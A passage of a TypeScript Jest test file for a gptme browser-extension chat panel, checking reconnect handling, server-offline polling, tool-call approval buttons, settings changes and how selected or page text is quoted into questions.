  expect(screen.getByRole('textbox')).toBeDisabled();

  // Only the server finishing the step unlocks the composer.
  await worker({ type: 'STEP_COMPLETE' });
  expect(screen.queryByRole('button', { name: 'Reconnect' })).not.toBeInTheDocument();
  expect(screen.getByRole('textbox')).toBeEnabled();
  expect(screen.getByRole('button', { name: 'Send' })).toBeEnabled();
});

it('keeps Reconnect after a Run that fails while detached', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('run it');

  const call = { toolId: 't1', title: 'save a.txt', body: '' };
  await worker({ type: 'TOOL_STATE', pendingTools: [call], runningTools: [], generating: true });
  // The first drop spends the automatic re-attach; the next one is final.
  await act(async () => fromDisconnect());
  await worker({ type: 'TOOL_STATE', pendingTools: [call], runningTools: [], generating: true });
  await act(async () => fromDisconnect());
  expect(screen.getByRole('button', { name: 'Reconnect' })).toBeInTheDocument();

  // The decision fails before anything re-attached: the server is still busy, so
  // Reconnect must come back instead of leaving the panel stuck.
  confirmResp = { ok: false, error: 'boom' };
  await act(async () => fireEvent.click(screen.getByRole('button', { name: 'Run' })));
  expect(screen.getByText('Error: boom')).toBeInTheDocument();
  expect(screen.getByRole('button', { name: 'Reconnect' })).toBeInTheDocument();
});

it('does not bring Reconnect back for an earlier failure while a later decision is attaching', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('run both');

  const a = { toolId: 'a', title: 'save a.txt', body: '' };
  const b = { toolId: 'b', title: 'save b.txt', body: '' };
  await worker({ type: 'TOOL_STATE', pendingTools: [a, b], runningTools: [], generating: true });
  await act(async () => fromDisconnect());
  await worker({ type: 'TOOL_STATE', pendingTools: [a, b], runningTools: [], generating: true });
  await act(async () => fromDisconnect());
  expect(screen.getByRole('button', { name: 'Reconnect' })).toBeInTheDocument();

  // `a` is still in flight when `b` succeeds and opens an ATTACH port.
  let failA: (value: Record<string, unknown>) => void = () => {};
  confirmResp = new Promise((resolve) => {
    failA = resolve;
  });
  const runIn = (title: string) =>
    within(screen.getByRole('group', { name: `Approve ${title}` })).getByRole('button', {
      name: 'Run',
    });
  await act(async () => fireEvent.click(runIn('save a.txt')));
  confirmResp = { ok: true };
  await act(async () => fireEvent.click(runIn('save b.txt')));

  await act(async () => failA({ ok: false, error: 'boom' }));
  expect(screen.getByText('Error: boom')).toBeInTheDocument();
  expect(screen.queryByRole('button', { name: 'Reconnect' })).not.toBeInTheDocument();
});

it('reports a final drop and offers Reconnect when the server is busy but no stream is open', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('run it');

  // The server reports it is generating for a tool; the panel has no local stream.
  const call = { toolId: 't1', title: 'save a.txt', body: '' };
  await worker({ type: 'TOOL_STATE', pendingTools: [call], runningTools: [], generating: true });

  // First drop spends the automatic re-attach (busy, re-attach budget intact).
  await act(async () => fromDisconnect());
  expect(screen.getAllByText(/Lost the extension connection/)).toHaveLength(1);

  // The re-attach confirms the same busy state, then the card is decided
  // elsewhere: `TOOL_STALE` clears the local stream and the pending card while
  // the server still reports generating.
  await worker({ type: 'TOOL_STATE', pendingTools: [call], runningTools: [], generating: true });
  confirmResp = { ok: true, alreadyHandled: true };
  await act(async () => fireEvent.click(screen.getByRole('button', { name: 'Run' })));
  expect(screen.queryByRole('group')).not.toBeInTheDocument();
  expect(screen.queryByRole('button', { name: 'Reconnect' })).not.toBeInTheDocument();

  // With the re-attach spent this drop is final. It must not be swallowed: the
  // composer is locked by `serverGenerating`, so Reconnect is the only way out.
  await act(async () => fromDisconnect());
  expect(screen.getAllByText(/Lost the extension connection/)).toHaveLength(2);
  expect(screen.getByRole('button', { name: 'Reconnect' })).toBeInTheDocument();
  expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled();

  portPosted.length = 0;
  await act(async () => fireEvent.click(screen.getByRole('button', { name: 'Reconnect' })));
  expect(portPosted.find((m) => m.type === 'ATTACH')).toBeDefined();
  // Gone on the click, not on the first event: a second click during the attach
  // round-trip would close the port that is about to deliver the reply.
  expect(screen.queryByRole('button', { name: 'Reconnect' })).not.toBeInTheDocument();

  // The re-attach is delivering the reply, so the button must stay gone.
  await worker({ type: 'TOKEN', token: 'Par' });
  expect(screen.queryByRole('button', { name: 'Reconnect' })).not.toBeInTheDocument();
  expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled();

  // A drop after real progress spends a fresh re-attach, so it is reported but not
  // final. A Reconnect that then drops before the server confirms is reported too,
  // so the click does not look like it did nothing.
  await act(async () => fromDisconnect());
  expect(screen.getAllByText(/Lost the extension connection/)).toHaveLength(3);
  await act(async () => fromDisconnect());
  expect(screen.getAllByText(/Lost the extension connection/)).toHaveLength(4);
  expect(screen.getByRole('button', { name: 'Reconnect' })).toBeInTheDocument();
});

describe('first use', () => {
  let answers: Record<string, Record<string, unknown>>;
  beforeEach(() => {
    jest.useFakeTimers();
    answers = {};
    Object.assign(chrome.runtime, {
      sendMessage: async (msg: Record<string, unknown>) => {
        sent.push(msg);
        return answers[String(msg.type)] ?? { ok: true, conversations: [] };
      },
    });
  });
  afterEach(() => jest.useRealTimers());

  it('connects by itself once the server is started', async () => {
    answers.PING = { ok: false };
    render(<ExtensionChat />);
    expect(await screen.findByText(/Server offline — run `gptme-server`/)).toBeInTheDocument();

    delete answers.PING;
    await act(async () => jest.advanceTimersByTimeAsync(3000));
    expect(screen.getByText('● Connected')).toBeInTheDocument();
  });

  it('says so when the server stops, and keeps an unsent question when it returns', async () => {
    render(<ExtensionChat />);
    expect(await screen.findByText('● Connected')).toBeInTheDocument();
    await send('hello');
    await worker({ type: 'ERROR', error: 'Failed to fetch' });
    await worker({ type: 'ERROR', error: 'Failed to fetch' });
    expect(screen.getByRole('textbox')).toBeEnabled();

    // One missed answer is not a stopped server.
    answers.PING = { ok: false };
    await act(async () => jest.advanceTimersByTimeAsync(3000));
    expect(screen.getByText('● Connected')).toBeInTheDocument();
    await act(async () => jest.advanceTimersByTimeAsync(3000));
    expect(screen.getByText(/Server offline — run `gptme-server`/)).toBeInTheDocument();

    delete answers.PING;
    await act(async () => jest.advanceTimersByTimeAsync(3000));
    expect(screen.getByText('● Connected')).toBeInTheDocument();
    expect(screen.getByText('hello')).toBeInTheDocument();
  });

  it.each([undefined, null])(
    'keeps polling after a missing worker response (%s)',
    async (missing) => {
      render(<ExtensionChat />);
      await screen.findByText('● Connected');
      const originalSend = chrome.runtime.sendMessage;
      Object.assign(chrome.runtime, {
        sendMessage: async (msg: Record<string, unknown>) =>
          msg.type === 'PING' ? missing : originalSend(msg),
      });

      await act(async () => jest.advanceTimersByTimeAsync(3000));
      expect(screen.getByText('● Connected')).toBeInTheDocument();
      await act(async () => jest.advanceTimersByTimeAsync(3000));
      expect(screen.getByText(/Server offline/)).toBeInTheDocument();

      Object.assign(chrome.runtime, { sendMessage: originalSend });
      await act(async () => jest.advanceTimersByTimeAsync(3000));
      expect(screen.getByText('● Connected')).toBeInTheDocument();
    }
  );

  it.each([0, 3000])('does not add up missed answers around a turn of %d ms', async (length) => {
    render(<ExtensionChat />);
    expect(await screen.findByText('● Connected')).toBeInTheDocument();
    answers.PING = { ok: false };
    await act(async () => jest.advanceTimersByTimeAsync(3000));
    await send('hello');
    await act(async () => jest.advanceTimersByTimeAsync(length));
    await worker({ type: 'REPLY', content: 'hi' });
    await worker({ type: 'STEP_COMPLETE' });

    await act(async () => jest.advanceTimersByTimeAsync(3000));
    expect(screen.getByText('● Connected')).toBeInTheDocument();
    await act(async () => jest.advanceTimersByTimeAsync(3000));
    expect(screen.getByText(/Server offline/)).toBeInTheDocument();
  });

  it('says so when the server stops under an answer it no longer follows', async () => {
    render(<ExtensionChat />);
    expect(await screen.findByText('● Connected')).toBeInTheDocument();
    await send('hello');
    await worker({ type: 'GENERATING' });
    await worker({ type: 'TOKEN', token: 'Par' });
    await act(async () => fromDisconnect());
    await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: true });
    await act(async () => fromDisconnect());

    answers.PING = { ok: false };
    await act(async () => jest.advanceTimersByTimeAsync(6000));
    expect(screen.getByText(/Server offline/)).toBeInTheDocument();
    expect(screen.getByRole('button', { name: 'Reconnect' })).toBeDisabled();

    delete answers.PING;
    await act(async () => jest.advanceTimersByTimeAsync(3000));
    expect(screen.getByRole('button', { name: 'Reconnect' })).toBeEnabled();
  });

  it('discards a failed poll from before a successful reattach', async () => {
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    await send('hello');
    await worker({ type: 'GENERATING' });
    await worker({ type: 'TOKEN', token: 'Par' });
    await act(async () => fromDisconnect());
    await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: true });
    await act(async () => fromDisconnect());

    answers.PING = { ok: false };
    await act(async () => jest.advanceTimersByTimeAsync(3000));
    let answer!: (value: unknown) => void;
    const originalSend = chrome.runtime.sendMessage;
    Object.assign(chrome.runtime, {
      sendMessage: (msg: Record<string, unknown>) =>
        msg.type === 'PING' ? new Promise((resolve) => (answer = resolve)) : originalSend(msg),
    });
    await act(async () => jest.advanceTimersByTimeAsync(3000));
    await act(async () => fireEvent.click(screen.getByRole('button', { name: 'Reconnect' })));
    await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: true });
    await worker({ type: 'TOKEN', token: 'tial' });
    await act(async () => answer({ ok: false }));
    expect(screen.getByText('● Connected')).toBeInTheDocument();
    await worker({ type: 'REPLY', content: 'Finished' });
    await worker({ type: 'STEP_COMPLETE' });
    expect(screen.getByRole('textbox')).toBeEnabled();
  });

  it.each(['Run', 'Skip'])('discards a failed poll from before a %s reattach', async (button) => {
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    await send('write it');
    const tool = { toolId: 't1', title: 'save a.txt', body: 'the body' };
    await worker({ type: 'TOOL_PENDING', tool });
    await worker({ type: 'STEP_COMPLETE' });
    await act(async () => fromDisconnect());
    await worker({ type: 'SNAPSHOT', pendingTools: [tool], runningTools: [], generating: false });
    await act(async () => fromDisconnect());

    answers.PING = { ok: false };
    await act(async () => jest.advanceTimersByTimeAsync(3000));
    let answer!: (value: unknown) => void;
    const originalSend = chrome.runtime.sendMessage;
    Object.assign(chrome.runtime, {
      sendMessage: (msg: Record<string, unknown>) =>
        msg.type === 'PING' ? new Promise((resolve) => (answer = resolve)) : originalSend(msg),
    });
    await act(async () => jest.advanceTimersByTimeAsync(3000));
    portPosted.length = 0;
    await act(async () => fireEvent.click(screen.getByRole('button', { name: button })));
    expect(sent.at(-1)).toMatchObject({
      type: 'CONFIRM_TOOL',
      toolId: 't1',
      action: button === 'Run' ? 'confirm' : 'skip',
    });
    expect(portPosted).toContainEqual(expect.objectContaining({ type: 'ATTACH' }));
    await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: false });
    await act(async () => answer({ ok: false }));
    expect(screen.getByText('● Connected')).toBeInTheDocument();
    expect(screen.getByRole('textbox')).toBeEnabled();
    expect(screen.getByRole('button', { name: 'New conversation' })).toBeEnabled();
  });

  it.each(['new', 'load'])(
    'discards a failed poll from before successful %s navigation',
    async (kind) => {
      answers.LIST_CONVS = { ok: true, conversations: [{ id: 'other', name: 'other chat' }] };
      answers.LOAD_CONV = { ok: true, conversation: { id: 'other', log: [] } };
      render(<ExtensionChat />);
      await screen.findByText('● Connected');
      answers.PING = { ok: false };
      await act(async () => jest.advanceTimersByTimeAsync(3000));
      let answer!: (value: unknown) => void;
      const originalSend = chrome.runtime.sendMessage;
      Object.assign(chrome.runtime, {
        sendMessage: (msg: Record<string, unknown>) =>
          msg.type === 'PING' ? new Promise((resolve) => (answer = resolve)) : originalSend(msg),
      });
      await act(async () => jest.advanceTimersByTimeAsync(3000));
      await act(async () => {
        if (kind === 'new')
          fireEvent.click(screen.getByRole('button', { name: 'New conversation' }));
        else fireEvent.change(screen.getByRole('combobox'), { target: { value: 'other' } });
      });
      expect(sent).toContainEqual(
        expect.objectContaining({ type: kind === 'new' ? 'CREATE_CONV' : 'LOAD_CONV' })
      );
      await act(async () => answer({ ok: false }));
      expect(screen.getByText('● Connected')).toBeInTheDocument();
      expect(screen.getByRole('textbox')).toBeEnabled();
      expect(screen.getByRole('button', { name: 'New conversation' })).toBeEnabled();
    }
  );

  it('keeps trying when the server fails to start a conversation', async () => {
    answers.CREATE_CONV = { ok: false, error: 'Failed to fetch' };
    render(<ExtensionChat />);
    expect(await screen.findByText(/Server error — Failed to fetch/)).toBeInTheDocument();

    delete answers.CREATE_CONV;
    await act(async () => jest.advanceTimersByTimeAsync(3000));
    expect(screen.getByText('● Connected')).toBeInTheDocument();
  });

  it('asks for the token, links to the settings, and connects once it is saved', async () => {
    answers.LIST_CONVS = { ok: false, error: 'getConversations failed: 401' };
    answers.CREATE_CONV = { ok: false, error: 'createConversation failed: 401' };
    render(<ExtensionChat />);
    expect(await screen.findByText(/Token needed — run `gptme-server token`/)).toBeInTheDocument();
    expect(screen.queryByText(/401/)).not.toBeInTheDocument();
    fireEvent.click(screen.getByRole('button', { name: 'Settings' }));
    expect(chrome.runtime.openOptionsPage).toHaveBeenCalled();

    answers = {};
    onSettings({ apiKey: { newValue: 'tok' } });
    await act(async () => jest.advanceTimersByTimeAsync(200));
    expect(screen.getByText('● Connected')).toBeInTheDocument();
  });

  it('sends a selection once, and not at all after it is dismissed', async () => {
    answers.GET_SELECTION = { lastSelection: 'line one\n\nline two' };
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    const input = screen.getByRole('textbox');
    const ask = async (value: string) => {
      fireEvent.change(input, { target: { value } });
      fireEvent.click(screen.getByRole('button', { name: 'Send' }));
      await worker({ type: 'STARTED' });
      await worker({ type: 'REPLY', content: 'ok' });
      await worker({ type: 'STEP_COMPLETE' });
      return portPosted.filter((m) => m.type === 'SEND_AND_STEP').at(-1)?.content;
    };
    expect(await ask('explain')).toBe(
      '[Page context]\nSelected text:\n> line one\n> \n> line two\n\nexplain'
    );
    // The worker clears its own copy when the server has the question.
    expect(sent).not.toContainEqual({ type: 'SELECTION', selection: '' });
    expect(await ask('and now?')).toBe('and now?');

    const update = (chrome.runtime.onMessage.addListener as jest.Mock).mock.calls[0][0];
    act(() => update({ type: 'SELECTION_UPDATE', selection: 'other' }));
    fireEvent.click(screen.getByRole('button', { name: 'Ask without the selection' }));
    expect(await ask('third')).toBe('third');
  });

  it('clears the selection that went out, and keeps a newer one', async () => {
    answers.GET_SELECTION = { lastSelection: 'eat fish' };
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    const update = (chrome.runtime.onMessage.addListener as jest.Mock).mock.calls[0][0];
    act(() => update({ type: 'SELECTION_UPDATE', selection: 'newer' }));
    // Another panel's question used up the old text: the newer one is not touched.
    act(() => update({ type: 'SELECTION_UPDATE', selection: '', used: 'eat fish' }));
    expect(screen.getByRole('button', { name: 'Ask without the selection' })).toBeInTheDocument();
    act(() => update({ type: 'SELECTION_UPDATE', selection: '', used: 'newer' }));
    expect(
      screen.queryByRole('button', { name: 'Ask without the selection' })
    ).not.toBeInTheDocument();
  });

  it('sends the open page once, when asked to, and hides it on reopening', async () => {
    const page = {
      title: 'Heron\nfacts',
      url: 'http://x/a',
      text: 'Herons\n\neat fish',
      cut: true,
    };
    const sendMessage = jest.fn(async () => page);
    Object.assign(chrome, { tabs: { query: async () => [{ id: 7 }], sendMessage } });
    const { unmount } = render(<ExtensionChat />);
    await screen.findByText('● Connected');
    const ask = async (value: string) => {
      fireEvent.change(screen.getByRole('textbox'), { target: { value } });
      fireEvent.click(screen.getByRole('button', { name: 'Send' }));
      await worker({ type: 'STARTED' });
      await worker({ type: 'REPLY', content: 'ok' });
      await worker({ type: 'STEP_COMPLETE' });
      return portPosted.filter((m) => m.type === 'SEND_AND_STEP').at(-1)?.content;
    };
    const add = () =>
      act(async () => fireEvent.click(screen.getByRole('button', { name: 'Add this page' })));

    expect(await ask('hi')).toBe('hi');
    expect(sendMessage).not.toHaveBeenCalled();

    await add();
    expect(sendMessage).toHaveBeenCalledWith(7, { type: 'GET_PAGE' });
    expect(screen.getByText(/^Page: Heron/)).toBeInTheDocument();
    expect(screen.getByText('(only the beginning)')).toBeInTheDocument();
    const content = await ask('what is it about?');
    expect(content).toBe(
      '[Page context]\nPage: Heron facts\nURL: http://x/a\nPage text (only the beginning):\n' +
        '> Herons\n> \n> eat fish\n\nwhat is it about?'
    );
    expect(await ask('more')).toBe('more');

    await add();
    fireEvent.click(screen.getByRole('button', { name: 'Ask without the page' }));
    expect(await ask('without')).toBe('without');

    sendMessage.mockRejectedValue(new Error('Receiving end does not exist'));
    await add();
    expect(screen.getByRole('alert')).toHaveTextContent("Can't read this page");
    unmount();

    answers.GET_SELECTION = { lastConversationId: 'c1' };
    const log = [{ role: 'user', content }];
    answers.LOAD_CONV = { ok: true, conversation: { id: 'c1', log } };
    render(<ExtensionChat />);
    expect(await screen.findByText('what is it about?')).toBeInTheDocument();
  });

  it('reopens a conversation without its prompt and quoted selection', async () => {
    answers.GET_SELECTION = { lastConversationId: 'c1' };
    const log = [
      { role: 'system', content: 'Output format: web interface' },
      { role: 'user', content: '[Page context]\nSelected text:\n> one\n> \n> two\n\nexplain' },
      { role: 'assistant', content: 'It means one' },
      { role: 'system', content: 'Saved to a.txt' },
      // Older versions quoted only the first line of a selection.
      {
        role: 'user',
        content: '[Page context]\nSelected text:\n> old one\nold two\n\nold question',
      },
      { role: 'user', content: '[Page context]\nSelected text:\n> foo\n\n> my own quote\n\nwhy?' },
    ];
    answers.LOAD_CONV = { ok: true, conversation: { id: 'c1', log } };
    render(<ExtensionChat />);
    expect(await screen.findByText('explain')).toBeInTheDocument();
    expect(screen.queryByText(/Output format/)).not.toBeInTheDocument();
    expect(screen.getByText('Saved to a.txt')).toBeInTheDocument();
    expect(screen.getByText('old question')).toBeInTheDocument();
    expect(screen.queryByText(/old two/)).not.toBeInTheDocument();
    // A question that itself starts with a quote keeps it.
    expect(screen.getByText(/my own quote/)).toBeInTheDocument();
    expect(screen.queryByText(/foo/)).not.toBeInTheDocument();
  });

  it('waits for the page before sending, so it reaches this question', async () => {
    let answerPage: (page: unknown) => void = () => {};
    const sendMessage = jest.fn(() => new Promise((resolve) => (answerPage = resolve)));
    Object.assign(chrome, { tabs: { query: async () => [{ id: 7 }], sendMessage } });
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    await act(async () => fireEvent.click(screen.getByRole('button', { name: 'Add this page' })));
    fireEvent.change(screen.getByRole('textbox'), { target: { value: 'what is it?' } });
    expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled();
    fireEvent.keyDown(screen.getByRole('textbox'), { key: 'Enter' });
    expect(portPosted.filter((m) => m.type === 'SEND_AND_STEP')).toHaveLength(0);

    await act(async () => answerPage({ title: 'T', url: 'http://x', text: 'body', cut: false }));
    fireEvent.click(screen.getByRole('button', { name: 'Send' }));
    expect(portPosted.filter((m) => m.type === 'SEND_AND_STEP').at(-1)?.content).toBe(
      '[Page context]\nPage: T\nURL: http://x\nPage text:\n> body\n\nwhat is it?'
    );
  });

  it('applies changed settings after the answer, not during it', async () => {
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    fireEvent.change(screen.getByRole('textbox'), { target: { value: 'hi' } });
    fireEvent.click(screen.getByRole('button', { name: 'Send' }));
    await worker({ type: 'REPLY', content: 'partial' });
    const pings = () => sent.filter((m) => m.type === 'PING').length;
    const before = pings();

    // A new token for the same server.
    onSettings({ apiKey: { oldValue: 'old', newValue: 'new' } });
    await act(async () => jest.advanceTimersByTimeAsync(200));
    expect(pings()).toBe(before);
    expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled();

    await worker({ type: 'STEP_COMPLETE' });
    await act(async () => jest.advanceTimersByTimeAsync(0));
    expect(pings()).toBe(before + 1);
  });

  it('leaves a turn that waits for approval on the old server when another one is saved', async () => {
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    await send('save it');
    await worker({ type: 'REPLY' });
    await worker({ type: 'TOOL_PENDING', tool: { toolId: 't1', title: 'save a.txt', body: 'b' } });
    await worker({ type: 'STEP_COMPLETE' });
    expect(screen.getByRole('group', { name: 'Approve save a.txt' })).toBeInTheDocument();
    const pings = () => sent.filter((m) => m.type === 'PING').length;
    const before = pings();

    onSettings({ serverUrl: { oldValue: 'http://one:5700', newValue: 'http://other:5700' } });
    await act(async () => jest.advanceTimersByTimeAsync(200));
    // Run and Skip would go to the new server, which has never heard of the call.
    expect(pings()).toBe(before + 1);
    expect(screen.queryByRole('group', { name: 'Approve save a.txt' })).not.toBeInTheDocument();
    expect(screen.getByRole('textbox')).toBeEnabled();
  });

  it('leaves the old turn when the first custom address is saved, but not for the default one', async () => {
    const pendingTool = async () => {
      await send('save it');
      await worker({ type: 'REPLY' });
      await worker({
        type: 'TOOL_PENDING',
        tool: { toolId: 't1', title: 'save a.txt', body: 'b' },
      });
      await worker({ type: 'STEP_COMPLETE' });
    };
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    await pendingTool();
    const pings = () => sent.filter((m) => m.type === 'PING').length;
    const before = pings();

    // Saved the default address: the same server, so the approval stays.
    onSettings({ serverUrl: { newValue: 'http://localhost:5700' } });
    await act(async () => jest.advanceTimersByTimeAsync(200));
    expect(pings()).toBe(before);
    expect(screen.getByRole('group', { name: 'Approve save a.txt' })).toBeInTheDocument();

    // Never saved before: Chrome gives no old value, and the old server was the default.
    onSettings({ serverUrl: { newValue: 'http://other:5700' } });
    await act(async () => jest.advanceTimersByTimeAsync(200));
    expect(pings()).toBe(before + 1);
    expect(screen.queryByRole('group', { name: 'Approve save a.txt' })).not.toBeInTheDocument();
  });

  it('drops the context once the server has the question, also if the stream then fails', async () => {
    answers.GET_SELECTION = { lastSelection: 'eat fish' };
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    await send('why?');
    expect(portPosted.at(-1)).toMatchObject({ type: 'SEND_AND_STEP', selection: 'eat fish' });
    await worker({ type: 'ACCEPTED' });
    // The worker clears its own copy before ACCEPTED; a second write could erase a newer selection.
    expect(sent).not.toContainEqual({ type: 'SELECTION', selection: '' });
    expect(screen.queryByText(/eat fish/)).not.toBeInTheDocument();
    await worker({ type: 'ERROR', error: 'SSE connection lost' });
    expect(screen.queryByText(/eat fish/)).not.toBeInTheDocument();
  });

  it('does not let a reconnect that is still loading replace a question sent meanwhile', async () => {
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    // Saved while idle: the reconnect starts, and the user types before it has answered.
    await act(async () => {
      onSettings({ apiKey: { oldValue: 'a', newValue: 'b' } });
      jest.advanceTimersByTime(200);
      await send('typed meanwhile');
    });
    await worker({ type: 'STARTED' });
    expect(screen.getByText('typed meanwhile')).toBeInTheDocument();
    expect(portPosted.filter((m) => m.type === 'SEND_AND_STEP')).toHaveLength(1);
  });

  it('holds the question back while the panel switches to another server', async () => {
    let holdPing = false;
    let answerHeldPing: (resp: unknown) => void = () => {};
    Object.assign(chrome.runtime, {
      sendMessage: (msg: Record<string, unknown>) => {
        sent.push(msg);
        if (msg.type === 'PING' && holdPing) {
          return new Promise((resolve) => (answerHeldPing = resolve));
        }
        return Promise.resolve(answers[String(msg.type)] ?? { ok: true, conversations: [] });
      },
    });
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    holdPing = true;
    // Saved while idle: the panel starts looking for the new address.
    await act(async () => {
      onSettings({ serverUrl: { oldValue: 'http://one:5700', newValue: 'http://other:5700' } });
      jest.advanceTimersByTime(200);
    });
    // The open conversation belongs to the old server, and the new one has not
    // answered yet, so a question now would reach a conversation it never made.
    expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled();
    fireEvent.change(screen.getByRole('textbox'), { target: { value: 'are you there?' } });
    fireEvent.keyDown(screen.getByRole('textbox'), { key: 'Enter' });
    expect(portPosted.filter((m) => m.type === 'SEND_AND_STEP')).toHaveLength(0);

    // Once the new server answers, the question goes to the conversation it made.
    await act(async () => {
      holdPing = false;
      answerHeldPing({ ok: true });
    });
    expect(screen.getByRole('button', { name: 'Send' })).toBeEnabled();
    await send('are you there?');
    expect(portPosted.filter((m) => m.type === 'SEND_AND_STEP')).toHaveLength(1);
  });

  it.each(['new', 'load', 'reconnect'])(
    'does not stay locked after a %s click while it switches to another server',
    async (kind) => {
      answers.LIST_CONVS = { ok: true, conversations: [{ id: 'other', name: 'other chat' }] };
      let answerPing: ((resp: unknown) => void) | undefined;
      let holdPing = false;
      Object.assign(chrome.runtime, {
        sendMessage: (msg: Record<string, unknown>) => {
          sent.push(msg);
          if (msg.type === 'PING' && holdPing)
            return new Promise((resolve) => (answerPing = resolve));
          return Promise.resolve(answers[String(msg.type)] ?? { ok: true });
        },
      });
      render(<ExtensionChat />);
      await screen.findByText('● Connected');
      if (kind === 'reconnect') {
        // An answer whose stream dropped twice: the panel offers Reconnect.
        await send('hello');
        await worker({ type: 'GENERATING' });
        await act(async () => fromDisconnect());
        await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: true });
        await act(async () => fromDisconnect());
      }
      const control =
        kind === 'load'
          ? screen.getByRole('combobox')
          : screen.getByRole('button', {
              name: kind === 'new' ? 'New conversation' : 'Reconnect',
            });
      expect(control).toBeEnabled();

      holdPing = true;
      await act(async () => {
        onSettings({ serverUrl: { oldValue: 'http://one:5700', newValue: 'http://other:5700' } });
        jest.advanceTimersByTime(200);
      });
      sent.length = 0;
      portPosted.length = 0;
      expect(control).toBeDisabled();
      await act(async () => {
        if (kind === 'load') fireEvent.change(control, { target: { value: 'other' } });
        else fireEvent.click(control);
      });
      // Nothing about the old conversation goes to a server that has not answered yet.
      expect(sent).toHaveLength(0);
      expect(portPosted).toHaveLength(0);

      await act(async () => {
        holdPing = false;
        answerPing?.({ ok: true });
      });
      expect(screen.getByRole('button', { name: 'Send' })).toBeEnabled();
      await send('are you there?');
      expect(portPosted.filter((m) => m.type === 'SEND_AND_STEP')).toHaveLength(1);
    }
  );

  it('lets a question go out on the new server after one was still waiting on the old', async () => {
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    // Sent, but the old server has not accepted it yet (no STARTED).
    await send('first');
    onSettings({ serverUrl: { oldValue: 'http://one:5700', newValue: 'http://other:5700' } });
    await act(async () => jest.advanceTimersByTimeAsync(200));
    await screen.findByText('● Connected');
    await send('second');
    expect(portPosted.filter((m) => m.type === 'SEND_AND_STEP')).toHaveLength(2);
  });

  it('lets a question go out when the new address serves the same conversation', async () => {
    answers.GET_SELECTION = { lastConversationId: 'c1' };
    answers.LOAD_CONV = { ok: true, conversation: { id: 'c1', log: [] } };
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    await send('first');
    onSettings({ serverUrl: { oldValue: 'http://one:5700', newValue: 'http://127.0.0.1:5700' } });
    await act(async () => jest.advanceTimersByTimeAsync(200));
    await screen.findByText('● Connected');
    await send('second');
    expect(portPosted.filter((m) => m.type === 'SEND_AND_STEP')).toHaveLength(2);
  });

  it('does not let a connect started for the old address reconnect the panel', async () => {
    const held: ((resp: unknown) => void)[] = [];
    Object.assign(chrome.runtime, {
      sendMessage: (msg: Record<string, unknown>) => {
        sent.push(msg);
        if (msg.type === 'PING') return new Promise((resolve) => held.push(resolve));
        return Promise.resolve(answers[String(msg.type)] ?? { ok: true, conversations: [] });
      },
    });
    render(<ExtensionChat />);
    await act(async () => jest.advanceTimersByTimeAsync(0));
    // The first connect is still waiting for its PING when the address changes.
    onSettings({ serverUrl: { oldValue: 'http://one:5700', newValue: 'http://other:5700' } });
    // It is answered before the new connect has started (the 200 ms settle).
    await act(async () => {
      held[0]({ ok: true });
      await jest.advanceTimersByTimeAsync(50);
    });
    expect(screen.queryByText('● Connected')).not.toBeInTheDocument();
    await act(async () => jest.advanceTimersByTimeAsync(200));
    await act(async () => {
      held[1]({ ok: true });
      await jest.advanceTimersByTimeAsync(50);
    });
    expect(screen.getByText('● Connected')).toBeInTheDocument();
  });

  it('does not offer Run or Skip on a turn left on an unreachable server', async () => {
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    await send('save it');
    await worker({ type: 'REPLY' });
    await worker({ type: 'TOOL_PENDING', tool: { toolId: 't1', title: 'save a.txt', body: 'b' } });
    await worker({ type: 'STEP_COMPLETE' });
    expect(screen.getByRole('group', { name: 'Approve save a.txt' })).toBeInTheDocument();

    answers.PING = { ok: false, error: 'Failed to fetch' };
    onSettings({ serverUrl: { oldValue: 'http://one:5700', newValue: 'http://other:5700' } });
    await act(async () => jest.advanceTimersByTimeAsync(200));
    // The new server never heard of the call, so neither button may send it there.
    expect(screen.getByRole('button', { name: 'Run' })).toBeDisabled();
    expect(screen.getByRole('button', { name: 'Skip' })).toBeDisabled();
    fireEvent.click(screen.getByRole('button', { name: 'Run' }));
    expect(sent.filter((m) => m.type === 'CONFIRM_TOOL')).toHaveLength(0);
  });

  it('keeps the selection and the page when the question did not arrive', async () => {
    const page = { title: 'Heron', url: 'http://x/a', text: 'Herons eat fish', cut: false };
    Object.assign(chrome, {
      tabs: { query: async () => [{ id: 7 }], sendMessage: async () => page },
    });
    answers.GET_SELECTION = { lastSelection: 'eat fish' };
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    await act(async () => fireEvent.click(screen.getByRole('button', { name: 'Add this page' })));
    await send('why?');
    await worker({ type: 'ERROR', error: 'postMessage failed: 500' });
    // The panel re-attaches once; an idle server snapshot releases the composer.
    await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: false });
    // Nothing was cleared in the worker either.
    expect(sent).not.toContainEqual({ type: 'SELECTION', selection: '' });

    await send('why?');
    const content = String(portPosted.filter((m) => m.type === 'SEND_AND_STEP').at(-1)?.content);
    expect(content).toContain('> eat fish');
    expect(content).toContain('Page: Heron');
    await worker({ type: 'STARTED' });
